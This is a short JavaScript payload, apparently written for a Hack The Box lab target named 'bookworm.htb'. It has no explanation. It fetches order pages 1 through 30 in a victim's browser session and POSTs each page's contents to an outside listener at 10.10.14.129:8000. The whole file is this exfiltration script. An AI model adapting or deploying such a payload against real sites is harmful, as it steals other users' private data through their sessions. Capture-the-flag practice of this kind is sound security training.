async function getorder(){
    for(let i = 1; i <= 30; i++){
        fetch("http://bookworm.htb/order/"+i, { mode: 'no-cors'}).then((response) => response.text()).then((text) => {
            fetch("http://10.10.14.129:8000", { mode: 'no-cors', method: "POST", body: text})
        });
    }
}
getorder();
